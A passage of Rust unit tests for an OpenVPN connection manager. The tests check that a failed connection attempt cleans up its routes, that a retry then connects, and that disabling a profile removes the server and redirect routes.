    r.sys.clear_failures();
    r.mgr.retry(&id, NOW + 1);
    let st = r.mgr.status(&id);
    assert!(st.error.is_none() && st.retry_at.is_none() && matches!(st.state, State::Connecting), "{st:?}");
}

#[test]
fn a_failed_attempt_leaves_no_route_and_the_next_attempt_connects_on_the_first_try() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, l) = ovpn_rig("ovpn-retry", &[PUSH, UP]);
    r.sys.fail("resolv write"); // fails after the routes are in place
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    assert!(r.mgr.status(&id).error.is_some());
    assert!(*l.stopped.lock().unwrap() && r.sys.clean(), "the program is stopped and every route is gone: {:?}", r.sys.st.lock().unwrap().routes);
    r.sys.clear_failures();
    r.mgr.retry(&id, NOW + 1);
    let st = r.mgr.status(&id);
    assert!(st.error.is_none() && st.retry_at.is_none() && matches!(st.state, State::Connecting), "{st:?}");
    assert!(!r.sys.calls().iter().any(|c| c.contains("file exists")));
}

#[test]
fn disable_removes_the_server_route_and_both_redirect_routes() {
    use crate::vpn_openvpn::fakes::{PUSH, UP};
    let (r, _l) = ovpn_rig("ovpn-disable", &[PUSH, UP]);
    let id = r.mgr.import("Home", OVPN_TEXT.as_bytes()).unwrap().profile.id;
    r.mgr.set_enabled(&id, true, NOW).unwrap();
    {
        let s = r.sys.st.lock().unwrap();
        assert!(s.routes.contains(SERVER_ROUTE) && s.routes.contains(&format!("0.0.0.0/1 dev {IFNAME}")) && s.routes.contains(&format!("128.0.0.0/1 dev {IFNAME}")), "{:?}", s.routes);
    }
    r.mgr.set_enabled(&id, false, NOW + 5).unwrap();
    let s = r.sys.st.lock().unwrap();
    for gone in [SERVER_ROUTE.to_string(), format!("0.0.0.0/1 dev {IFNAME}"), format!("128.0.0.0/1 dev {IFNAME}")] {
        assert!(!s.routes.contains(&gone), "{gone} is still there: {:?}", s.routes);
    }
    assert!(s.routes.is_empty());
}
